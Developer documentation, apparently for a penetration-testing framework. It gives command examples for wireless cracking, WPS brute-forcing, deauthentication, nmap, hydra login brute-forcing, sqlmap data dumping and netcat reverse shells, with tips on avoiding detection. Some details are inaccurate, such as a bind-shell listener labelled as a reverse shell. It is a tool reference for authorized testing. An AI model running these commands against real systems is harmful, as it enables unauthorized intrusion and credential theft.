# Developer Documentation

## Tools & Technologies Reference

This document provides detailed information about all security tools integrated into the framework, including their purpose, usage, and technical details.

---

## 📡 Core Wireless Tools

### aircrack-ng
**Category**: Wireless Security Testing Suite  
**Purpose**: Complete suite for auditing wireless networks  
**Version**: 1.6+  
**Website**: https://www.aircrack-ng.org/

#### Features
- WEP and WPA/WPA2-PSK key cracking
- Packet capture and export
- Fake access point creation
- Packet injection
- Support for multiple wireless chipsets

#### Command Examples
```bash
# Crack WPA handshake with wordlist
aircrack-ng -w wordlist.txt capture-01.cap

# Crack with specific BSSID
aircrack-ng -b AA:BB:CC:DD:EE:FF -w wordlist.txt capture.cap

# Show captured handshakes
aircrack-ng capture.cap
```

#### Integration Notes
- Used for password cracking operations
- Requires captured .cap or .pcap files
- Performance depends on CPU and wordlist size

---

### airodump-ng
**Category**: Wireless Packet Capture  
**Purpose**: Capture raw 802.11 frames for analysis  
**Part of**: aircrack-ng suite

#### Features
- Real-time wireless network detection
- Channel hopping
- Handshake capture
- CSV and CAP file output
- Client station detection

#### Command Examples
```bash
# Scan all channels
airodump-ng wlan0mon

# Target specific AP
airodump-ng --bssid AA:BB:CC:DD:EE:FF -c 6 -w output wlan0mon

# Show only WPA networks
airodump-ng --encrypt wpa wlan0mon
```

#### Output Files
- `.cap` - Packet capture file
- `.csv` - Network information
- `.kismet.csv` - Kismet format
- `.kismet.netxml` - Kismet XML

#### Integration Notes
- Background process for handshake capture
- Requires monitor mode interface
- Process must be properly terminated

---

### aireplay-ng
**Category**: Packet Injection  
**Purpose**: Generate traffic for WEP/WPA cracking  
**Part of**: aircrack-ng suite

#### Features
- Deauthentication attacks
- Fake authentication
- Interactive packet replay
- ARP request replay
- Fragmentation attacks

#### Command Examples
```bash
# Deauth all clients from AP
aireplay-ng -0 10 -a AA:BB:CC:DD:EE:FF wlan0mon

# Deauth specific client
aireplay-ng -0 5 -a AA:BB:CC:DD:EE:FF -c BB:CC:DD:EE:FF:00 wlan0mon

# Fake authentication
aireplay-ng -1 0 -e ESSID -a AA:BB:CC:DD:EE:FF wlan0mon
```

#### Attack Types
- `-0` : Deauthentication
- `-1` : Fake authentication
- `-2` : Interactive packet replay
- `-3` : ARP request replay
- `-4` : KoreK chopchop attack
- `-5` : Fragmentation attack

#### Integration Notes
- Used to force handshake capture
- Requires monitor mode
- Legal only with authorization

---

### reaver
**Category**: WPS Attack Tool  
**Purpose**: Brute-force WPS PIN recovery  
**Version**: 1.6+  
**Website**: https://github.com/t6x/reaver-wps-fork-t6x

#### Features
- WPS PIN brute-forcing
- Pixie Dust attack support
- Automatic channel detection
- Progress saving/resuming
- Multiple attack strategies

#### Command Examples
```bash
# Basic WPS attack
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv

# Pixie Dust attack
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv -K

# With delay and timeout
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv -d 5 -T 0.5
```

#### Common Options
- `-i` : Interface
- `-b` : BSSID
- `-vv` : Verbose output
- `-K` : Pixie Dust attack
- `-d` : Delay between attempts
- `-T` : Timeout period
- `-c` : Channel

#### Integration Notes
- Can take hours to complete
- Success rate varies by router model
- Some routers have rate limiting

---

### pixiewps
**Category**: WPS PIN Recovery  
**Purpose**: Offline WPS PIN attack  
**Version**: 1.4+  
**Website**: https://github.com/wiire-a/pixiewps

#### Features
- Offline PIN calculation
- Works with weak random number generators
- Fast execution
- No network interaction needed

#### Command Examples
```bash
# Basic usage
pixiewps -e <pke> -r <pkr> -s <e-hash1> -z <e-hash2> -a <authkey> -n <e-nonce>

# With verbose output
pixiewps -e <pke> -r <pkr> -s <e-hash1> -z <e-hash2> -v
```

#### Integration Notes
- Often used with reaver
- Requires specific data from WPS exchange
- Very fast compared to brute-force

---

### bully
**Category**: WPS Brute-Force  
**Purpose**: Alternative WPS attack tool  
**Version**: 1.4+  
**Website**: https://github.com/aanarchyy/bully

#### Features
- WPS PIN brute-forcing
- Fewer dependencies than reaver
- Different attack algorithms
- Progress tracking

#### Command Examples
```bash
# Basic attack
bully wlan0mon -b AA:BB:CC:DD:EE:FF -c 6

# With verbose output
bully wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -v 3

# Save session
bully wlan0mon -b AA:BB:CC:DD:EE:FF -c 6 -s session.txt
```

#### Integration Notes
- Alternative to reaver
- Different success rates on different routers
- Can resume interrupted sessions

---

### wifite
**Category**: Automated Wireless Auditing  
**Purpose**: Automated wireless attack framework  
**Version**: 2.0+  
**Website**: https://github.com/derv82/wifite2

#### Features
- Automated WEP/WPA/WPS attacks
- Target selection menu
- Multiple attack methods
- Automatic tool integration
- Clean output and logging

#### Command Examples
```bash
# Interactive mode
wifite

# Attack all WPA networks
wifite --wpa

# Attack specific BSSID
wifite -b AA:BB:CC:DD:EE:FF

# Use custom wordlist
wifite --dict /path/to/wordlist.txt
```

#### Integration Notes
- Wrapper around aircrack-ng suite
- Good for beginners
- Less granular control than individual tools

---

## 🌐 Network & Web Tools

### nmap
**Category**: Network Scanner  
**Purpose**: Network discovery and security auditing  
**Version**: 7.80+  
**Website**: https://nmap.org/

#### Features
- Port scanning
- Service/version detection
- OS detection
- NSE scripting engine
- Output formats (XML, JSON, grepable)

#### Command Examples
```bash
# Basic scan
nmap 192.168.1.1

# Scan entire subnet
nmap 192.168.1.0/24

# Service version detection
nmap -sV 192.168.1.1

# OS detection
nmap -O 192.168.1.1

# Aggressive scan
nmap -A 192.168.1.1

# Scan specific ports
nmap -p 22,80,443 192.168.1.1

# TCP SYN scan (stealth)
nmap -sS 192.168.1.1

# UDP scan
nmap -sU 192.168.1.1

# Ping sweep
nmap -sn 192.168.1.0/24
```

#### Scan Types
- `-sS` : TCP SYN scan (stealth)
- `-sT` : TCP connect scan
- `-sU` : UDP scan
- `-sn` : Ping scan (no port scan)
- `-sV` : Version detection
- `-O` : OS detection
- `-A` : Aggressive scan (OS, version, scripts)

#### NSE Scripts
```bash
# Vulnerability scan
nmap --script vuln 192.168.1.1

# SMB enumeration
nmap --script smb-enum-shares 192.168.1.1

# HTTP enumeration
nmap --script http-enum 192.168.1.1
```

#### Integration Notes
- Essential for network reconnaissance
- Can be slow on large networks
- Respect rate limiting to avoid detection

---

### nikto
**Category**: Web Server Scanner  
**Purpose**: Web server vulnerability scanning  
**Version**: 2.1.6+  
**Website**: https://github.com/sullo/nikto

#### Features
- 6700+ potential dangerous files/programs
- Outdated server detection
- Server configuration issues
- HTTP method testing
- SSL/TLS testing

#### Command Examples
```bash
# Basic scan
nikto -h http://192.168.1.1

# Scan with specific port
nikto -h http://192.168.1.1:8080

# Output to file
nikto -h http://192.168.1.1 -o report.html -Format html

# Scan HTTPS
nikto -h https://example.com

# Tune specific tests
nikto -h http://192.168.1.1 -Tuning 1,2,3
```

#### Tuning Options
- `1` : Interesting files
- `2` : Misconfiguration
- `3` : Information disclosure
- `4` : Injection (XSS/Script/HTML)
- `5` : Remote file retrieval
- `6` : Denial of Service
- `7` : Remote file retrieval
- `8` : Command execution
- `9` : SQL injection

#### Output Formats
- `csv` : Comma-separated values
- `html` : HTML report
- `txt` : Text file
- `xml` : XML format

#### Integration Notes
- Noisy scanner (easily detected)
- Can take significant time
- Use with caution on production systems

---

### gobuster
**Category**: Directory/File Brute-Forcer  
**Purpose**: Enumerate directories and files on web servers  
**Version**: 3.1+  
**Website**: https://github.com/OJ/gobuster

#### Features
- Directory/file enumeration
- DNS subdomain brute-forcing
- Virtual host brute-forcing
- Fast performance (written in Go)
- Custom wordlist support

#### Command Examples
```bash
# Directory brute-force
gobuster dir -u http://192.168.1.1 -w /usr/share/wordlists/dirb/common.txt

# With file extensions
gobuster dir -u http://192.168.1.1 -w wordlist.txt -x php,html,txt

# DNS subdomain enumeration
gobuster dns -d example.com -w wordlist.txt

# Vhost enumeration
gobuster vhost -u http://example.com -w wordlist.txt

# With authentication
gobuster dir -u http://192.168.1.1 -w wordlist.txt -U username -P password

# Show all results (including errors)
gobuster dir -u http://192.168.1.1 -w wordlist.txt -k -v
```

#### Modes
- `dir` : Directory/file enumeration
- `dns` : DNS subdomain enumeration
- `vhost` : Virtual host enumeration
- `s3` : AWS S3 bucket enumeration

#### Common Options
- `-u` : URL
- `-w` : Wordlist path
- `-x` : File extensions
- `-t` : Number of threads
- `-k` : Skip SSL verification
- `-v` : Verbose output
- `-o` : Output file

#### Integration Notes
- Fast and efficient
- Use appropriate wordlists for better results
- Respect rate limits to avoid detection

---

### hydra
**Category**: Network Login Cracker  
**Purpose**: Password brute-forcing for various protocols  
**Version**: 9.0+  
**Website**: https://github.com/vanhauser-thc/thc-hydra

#### Features
- 50+ protocol support
- Parallel connections
- Flexible target specification
- Resume capability
- Proxy support

#### Supported Protocols
SSH, FTP, HTTP, HTTPS, SMTP, POP3, IMAP, MySQL, PostgreSQL, RDP, SMB, Telnet, VNC, and more

#### Command Examples
```bash
# SSH brute-force
hydra -l admin -P passwords.txt ssh://192.168.1.1

# Multiple usernames
hydra -L users.txt -P passwords.txt ssh://192.168.1.1

# HTTP POST form
hydra -l admin -P passwords.txt 192.168.1.1 http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"

# FTP brute-force
hydra -l admin -P passwords.txt ftp://192.168.1.1

# With verbose output
hydra -l admin -P passwords.txt -V ssh://192.168.1.1

# Limit parallel tasks
hydra -l admin -P passwords.txt -t 4 ssh://192.168.1.1
```

#### Common Options
- `-l` : Single username
- `-L` : Username list
- `-p` : Single password
- `-P` : Password list
- `-t` : Parallel tasks
- `-V` : Verbose output
- `-f` : Exit after first found pair
- `-o` : Output file

#### Integration Notes
- Can be resource-intensive
- Many failed attempts trigger account lockouts
- Use responsibly to avoid DoS

---

### sqlmap
**Category**: SQL Injection Tool  
**Purpose**: Automated SQL injection and database takeover  
**Version**: 1.5+  
**Website**: https://sqlmap.org/

#### Features
- Automatic SQL injection detection
- Database fingerprinting
- Data extraction
- Database takeover
- File system access
- Out-of-band connections

#### Supported Databases
MySQL, PostgreSQL, Oracle, Microsoft SQL Server, SQLite, Access, DB2, Firebird, Sybase, SAP MaxDB

#### Command Examples
```bash
# Basic scan
sqlmap -u "http://example.com/page.php?id=1"

# With POST data
sqlmap -u "http://example.com/login" --data="user=admin&pass=test"

# Enumerate databases
sqlmap -u "http://example.com/page.php?id=1" --dbs

# Enumerate tables
sqlmap -u "http://example.com/page.php?id=1" -D database_name --tables

# Dump table data
sqlmap -u "http://example.com/page.php?id=1" -D database_name -T table_name --dump

# Batch mode (no prompts)
sqlmap -u "http://example.com/page.php?id=1" --batch

# Risk and level
sqlmap -u "http://example.com/page.php?id=1" --risk=3 --level=5
```

#### Risk Levels (0-3)
- `0` : Default, less intrusive
- `1` : Includes heavy query time-based tests
- `2` : Includes heavy query time-based tests + OR-based
- `3` : Includes OR-based tests + UPDATE queries

#### Test Levels (1-5)
- `1` : Limited tests
- `2` : Default
- `3` : Includes Cookie tests
- `4` : Includes User-Agent and Referer
- `5` : Includes Host header tests

#### Integration Notes
- Can be destructive (use --risk and --level carefully)
- Generates significant traffic
- Always test with authorization

---

## 🛠️ Utilities

### crunch
**Category**: Wordlist Generator  
**Purpose**: Create custom wordlists based on patterns  
**Version**: 3.6+  
**Website**: https://sourceforge.net/projects/crunch-wordlist/

#### Features
- Pattern-based generation
- Character set specification
- Multiple output formats
- Size estimation
- Permutation and combination

#### Command Examples
```bash
# Generate 4-8 character passwords
crunch 4 8

# With custom character set
crunch 4 8 abcdefghijklmnopqrstuvwxyz0123456789

# Save to file
crunch 4 8 -o wordlist.txt

# With pattern (@=lowercase, ,=uppercase, %=numbers, ^=symbols)
crunch 8 8 -t pass@@@@

# With specific pattern
crunch 8 8 -t 2021@@@@

# Split into multiple files
crunch 8 8 -b 100mb -o START
```

#### Pattern Characters
- `@` : Lowercase letters
- `,` : Uppercase letters
- `%` : Numbers
- `^` : Special characters

#### Integration Notes
- Can generate massive files (plan storage)
- Useful for targeted attacks
- Consider using existing wordlists first

---

### netcat (nc)
**Category**: Network Utility  
**Purpose**: Read/write data across network connections  
**Version**: Traditional 1.10  
**Website**: http://netcat.sourceforge.net/

#### Features
- Port scanning
- File transfer
- Backdoor/reverse shell
- Port listening
- Banner grabbing

#### Command Examples
```bash
# Listen on port
nc -lvnp 4444

# Connect to port
nc 192.168.1.1 80

# Transfer file (sender)
nc -lvnp 4444 < file.txt

# Transfer file (receiver)
nc 192.168.1.1 4444 > file.txt

# Banner grabbing
echo "" | nc 192.168.1.1 80

# Port scanning
nc -zv 192.168.1.1 1-1000

# Reverse shell (listener)
nc -lvnp 4444 -e /bin/bash

# Reverse shell (connector)
nc 192.168.1.1 4444 -e /bin/bash
```

#### Common Options
- `-l` : Listen mode
- `-v` : Verbose output
- `-n` : No DNS lookup
- `-p` : Port number
- `-e` : Execute program
- `-z` : Zero-I/O (scanning)
- `-u` : UDP mode

#### Integration Notes
- Versatile tool for multiple purposes
- Often used for reverse shells
- Alternative: ncat (nmap version)

---

### xterm
**Category**: Terminal Emulator  
**Purpose**: X Window System terminal emulator  
**Version**: 353+  
**Website**: https://invisible-island.net/xterm/

#### Features
- Multiple terminal instances
- Color support
- Mouse support
- UTF-8 support
- Configurable appearance

#### Command Examples
```bash
# Open new terminal
xterm

# With title
xterm -title "My Terminal"

# Execute command
xterm -e "bash -c 'command; exec bash'"

# With specific size
xterm -geometry 80x24

# With custom colors
xterm -fg white -bg black
```

#### Integration Notes
- Used for spawning separate terminal instances
- Required for some multi-window operations
- Can be replaced with other terminal emulators

---

### wordlists
**Category**: Password Lists  
**Purpose**: Common password and username lists  
**Location**: `/usr/share/wordlists/`

#### Common Wordlists

##### rockyou.txt
- **Size**: ~139MB (uncompressed)
- **Entries**: 14+ million passwords
- **Source**: Real passwords from data breach
- **Use**: General password cracking

```bash
# Extract (if gzipped)
sudo gunzip /usr/share/wordlists/rockyou.txt.gz

# Use with aircrack-ng
aircrack-ng -w /usr/share/wordlists/rockyou.txt capture.cap
```

##### dirb Wordlists
- **Location**: `/usr/share/wordlists/dirb/`
- **Types**: common.txt, big.txt, small.txt
- **Use**: Directory enumeration

##### dirbuster Wordlists
- **Location**: `/usr/share/wordlists/dirbuster/`
- **Types**: Various sizes and categories
- **Use**: Web directory brute-forcing

##### SecLists (if installed)
- **Location**: `/usr/share/seclists/`
- **Categories**: Passwords, Usernames, Fuzzing, Payloads
- **Use**: Comprehensive security testing

#### Integration Notes
- Choose appropriate wordlist for task
- Larger isn't always better
- Consider creating targeted wordlists

---

## 🔧 Development Guidelines

### Error Handling
```python
try:
    CommandRunner.run(["tool", "args"], "description")
except SecurityToolError as e:
    logger.error(f"Operation failed: {e}")
    print(f"❌ Error: {e}")
```

### Input Validation
```python
# Always validate before execution
if not Validator.is_valid_bssid(bssid):
    raise SecurityToolError("Invalid BSSID format")

if not Validator.is_valid_port(port):
    raise SecurityToolError("Invalid port number")
```

### Logging
```python
# Log important operations
logger.info(f"Starting operation on {target}")
logger.warning(f"Unusual condition detected")
logger.error(f"Operation failed: {error}")
```

### Process Management
```python
# Always clean up subprocesses
process = subprocess.Popen([...])
try:
    # Do work
    pass
finally:
    process.terminate()
    process.wait(timeout=5)
```

---

## 📚 Additional Resources

### Official Documentation
- [Aircrack-ng Wiki](https://www.aircrack-ng.org/doku.php)
- [Nmap Book](https://nmap.org/book/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [Kali Tools](https://www.kali.org/tools/)

### Learning Platforms
- [Hack The Box](https://www.hackthebox.eu/)
- [TryHackMe](https://tryhackme.com/)
- [PentesterLab](https://pentesterlab.com/)
- [OverTheWire](https://overthewire.org/)

### Books
- "The Web Application Hacker's Handbook" by Dafydd Stuttard
- "Metasploit: The Penetration Tester's Guide" by David Kennedy
- "Penetration Testing: A Hands-On Introduction to Hacking" by Georgia Weidman

---

## 🤝 Contributing Tools

When adding new tools to the framework:

1. **Document thoroughly** - Include purpose, features, examples
2. **Add validation** - Ensure input validation
3. **Error handling** - Proper exception handling
4. **Logging** - Log all operations
5. **Testing** - Test in isolated environment
6. **Legal compliance** - Ensure authorized use only

---

## 📝 Version History

### Tool Versions Used
- aircrack-ng: 1.6+
- nmap: 7.80+
- hydra: 9.0+
- nikto: 2.1.6+
- sqlmap: 1.5+
- gobuster: 3.1+
- reaver: 1.6+

### Compatibility
- Tested on: Kali Linux 2023.x, Ubuntu 20.04+, Debian 11+
- Python: 3.7+
- Kernel: 5.x+

---

**Last Updated**: October 2025  
**Maintainer**: Sanjeev Bhandari (@RealSanjeev)